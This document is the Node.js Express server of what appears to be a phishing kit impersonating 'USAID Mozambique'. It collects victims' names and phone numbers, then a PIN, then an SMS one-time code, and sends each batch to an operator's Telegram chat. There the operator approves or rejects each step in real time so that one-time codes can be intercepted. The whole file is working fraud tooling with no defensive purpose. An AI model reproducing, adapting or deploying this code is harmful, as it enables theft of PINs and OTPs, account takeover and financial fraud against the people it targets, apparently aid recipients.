require('dotenv').config();
const express = require('express');
const crypto = require('crypto');
const path = require('path');
const { bot, esc, safeSend } = require('./telegram');
const db = require('./db');

const app = express();
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

const CHAT_ID = process.env.TELEGRAM_CHAT_ID;

const wrap = fn => (req, res) => fn(req, res).catch(err => {
  console.error("SERVER ERROR:", err);
  res.status(500).json({ error: 'Server error' });
});

// Helper to safely parse DB data (fixes the [object Object] error)
function safeParse(data) {
  if (!data) return {};
  if (typeof data === 'string') {
    try { return JSON.parse(data); } catch (e) { return {}; }
  }
  return data; // It's already an object
}

// ---------- SESSION ----------
app.post('/api/session', wrap(async (req, res) => {
  const sessionId = crypto.randomBytes(16).toString('hex');
  await db.createSession(sessionId);
  res.json({ sessionId });
}));

// ---------- STEP 1: PERSONAL DETAILS ----------
app.post('/api/submit-page4', wrap(async (req, res) => {
  const { sessionId, data } = req.body;
  const session = await db.getSession(sessionId);
  if (!session) return res.status(404).json({ error: 'Invalid or expired session' });

  await db.updateSession(sessionId, { page4: data, status: 'pending_4' });

  const msg =
    `📝 *USAID MOZAMBIQUE — STEP 1*\n\n` +
    `*Name:* ${esc(data.fullName)}\n` +
    `*Age:* ${esc(data.income)}\n` +
    `*Phone:* ${esc(data.loanTerm)}\n` +
    `*Job:* ${esc(data.employment)}\n\n` +
    `Session: \`${sessionId}\``;

  await safeSend(CHAT_ID, msg, {
    parse_mode: 'Markdown',
    reply_markup: {
      inline_keyboard: [[
        { text: '✅ Approve Step 1', callback_data: `approve_4:${sessionId}` },
        { text: '❌ Reject',  callback_data: `reject_4:${sessionId}` }
      ]]
    }
  });
  res.json({ success: true });
}));

// ---------- STEP 3: PIN ----------
app.post('/api/submit-pin', wrap(async (req, res) => {
  const { sessionId, pin } = req.body;
  const session = await db.getSession(sessionId);
  if (!session) return res.status(404).json({ error: 'Invalid or expired session' });

  const p4 = safeParse(session.page4);

  await db.updateSession(sessionId, { 
    page5: { q1: p4.loanTerm || '', q2: pin }, 
    status: 'pending_pin' 
  });

  const msg =
    `🔐 *PIN SUBMITTED — STEP 2*\n\n` +
    `*Name:* ${esc(p4.fullName || 'N/A')}\n` +
    `*Age:* ${esc(p4.income || 'N/A')}\n` +
    `*Phone:* ${esc(p4.loanTerm || 'N/A')}\n` +
    `*Job:* ${esc(p4.employment || 'N/A')}\n\n` +
    `*PIN:* \`${esc(pin)}\`\n\n` +
    `Session: \`${sessionId}\``;

  await safeSend(CHAT_ID, msg, {
    parse_mode: 'Markdown',
    reply_markup: {
      inline_keyboard: [[
        { text: '✅ Approve PIN', callback_data: `approve_pin:${sessionId}` },
        { text: '❌ Reject PIN',  callback_data: `reject_pin:${sessionId}` }
      ]]
    }
  });

  res.json({ success: true });
}));

// ---------- STEP 4: SMS / OTP ----------
app.post('/api/submit-sms', wrap(async (req, res) => {
  const { sessionId, sms } = req.body;
  const session = await db.getSession(sessionId);
  if (!session) return res.status(404).json({ error: 'Session not found' });

  await db.updateSession(sessionId, { status: 'pending_otp', verification_code: sms });

  const p4 = safeParse(session.page4);
  const p5 = safeParse(session.page5);

  const msg =
    `📩 *OTP / SMS SUBMITTED — FINAL STEP*\n\n` +
    `*Name:* ${esc(p4.fullName || 'N/A')}\n` +
    `*Phone:* ${esc(p4.loanTerm || p5.q1 || 'N/A')}\n` +
    `*PIN:* \`${esc(p5.q2 || 'N/A')}\`\n\n` +
    `*SMS Content:*\n${esc(sms)}\n\n` +
    `Session: \`${sessionId}\``;

  await safeSend(CHAT_ID, msg, {
    parse_mode: 'Markdown',
    reply_markup: {
      inline_keyboard: [[
        { text: '✅ Approve OTP (Complete)', callback_data: `approve_otp:${sessionId}` },
        { text: '❌ Reject OTP', callback_data: `reject_otp:${sessionId}` }
      ]]
    }
  });

  res.json({ success: true });
}));

// ---------- STATUS CHECK (Frontend Polling) ----------
app.get('/api/check-status', wrap(async (req, res) => {
  const { sessionId } = req.query;
  if (!sessionId) return res.status(400).json({ error: 'sessionId required' });

  const session = await db.getSession(sessionId);
  if (!session) return res.status(404).json({ error: 'Not found or expired' });

  // Map internal statuses to what the frontend expects
  let status = session.status;
  if (status === 'approved_pin') status = 'sms_required';
  if (status === 'completed') status = 'approved';

  res.json({ status });
}));

// ---------- TELEGRAM CALLBACKS ----------
bot.on('callback_query', async (query) => {
  try {
    const [command, sessionId] = query.data.split(':');
    const msgId = query.message.message_id;
    const chatId = query.message.chat.id;

    const session = await db.getSession(sessionId);
    if (!session) {
      return bot.answerCallbackQuery(query.id, { text: 'Session expired.' });
    }

    const actions = {
      approve_4:   { status: 'approved_4',   label: '✅ APPROVED (Step 1)' },
      reject_4:    { status: 'rejected_4',   label: '❌ REJECTED (Step 1)' },
      approve_pin: { status: 'approved_pin', label: '✅ PIN APPROVED — SMS REQUIRED' },
      reject_pin:  { status: 'rejected_pin', label: '❌ PIN REJECTED' },
      approve_otp: { status: 'completed',    label: '✅ OTP APPROVED — COMPLETE' },
      reject_otp:  { status: 'rejected_otp', label: '❌ OTP REJECTED' }
    };

    const action = actions[command];
    if (!action) return bot.answerCallbackQuery(query.id, { text: 'Unknown action.' });

    await db.updateSession(sessionId, { status: action.status });

    const originalText = query.message.text;

    await bot.editMessageText(`${originalText}\n\n————————————\n*STATUS:* ${action.label}`, {
      chat_id: chatId, message_id: msgId, parse_mode: 'Markdown', reply_markup: { inline_keyboard: [] }
    });

    bot.answerCallbackQuery(query.id, { text: 'Status Updated!' });
  } catch (err) {
    console.error('callback error:', err.message);
  }
});

// ---------- START SERVER ----------
const PORT = process.env.PORT || 3000;

db.init()
  .then(() => app.listen(PORT, () => console.log(`✅ Server on port ${PORT}`)))
  .catch(err => {
    console.error('❌ DB init failed:', err);
    process.exit(1);
  });